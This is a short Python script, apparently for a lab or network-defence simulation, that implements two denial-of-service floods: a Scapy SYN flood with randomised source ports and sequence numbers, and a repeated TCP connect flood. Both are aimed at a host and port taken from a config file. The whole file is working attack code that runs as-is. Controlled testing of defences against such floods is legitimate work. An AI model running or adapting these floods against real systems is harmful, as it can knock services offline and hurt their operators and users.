# attack_sim.py
from utils_config import load_config
cfg = load_config()
HOST = cfg["HOST"]
PORT = cfg["PORT"]
METHOD = cfg["ATTACK"]["method"]
COUNT = int(cfg["ATTACK"]["count"])
BURST_DELAY = float(cfg["ATTACK"]["burst_delay"])

def scapy_syn_flood(count=COUNT, burst_delay=BURST_DELAY):
    try:
        from scapy.all import IP, TCP, send
    except Exception as e:
        print("[attack] Scapy import failed:", e)
        return

    import random, time
    for i in range(count):
        sport = random.randint(1024, 65535)
        ip = IP(dst=HOST)
        tcp = TCP(dport=PORT, sport=sport, flags="S", seq=random.randint(0, 0xFFFF))
        pkt = ip / tcp
        send(pkt, verbose=0)
        if burst_delay:
            time.sleep(burst_delay)
    print(f"[attack] Sent {count} SYN packets to {HOST}:{PORT}")

def tcp_connect_flood(count=COUNT, pause=0.0):
    import socket, time
    for i in range(count):
        try:
            s = socket.socket()
            s.settimeout(0.5)
            s.connect((HOST, PORT))
            s.sendall(b"attack-%d" % i)
            try:
                s.recv(1024)
            except:
                pass
            s.close()
        except Exception:
            pass
        if pause:
            time.sleep(pause)
    print(f"[attack] Sent {count} TCP connect attempts to {HOST}:{PORT}")

if __name__ == "__main__":
    print(f"[attack] method={METHOD}, count={COUNT}")
    if METHOD == "scapy_syn":
        print("[attack] Using scapy SYN flood (requires Admin & Npcap).")
        try:
            scapy_syn_flood()
        except PermissionError as pe:
            print("[attack] Permission error, try running as Administrator.")
    else:
        print("[attack] Using tcp_connect flood (no raw packets).")
        tcp_connect_flood()
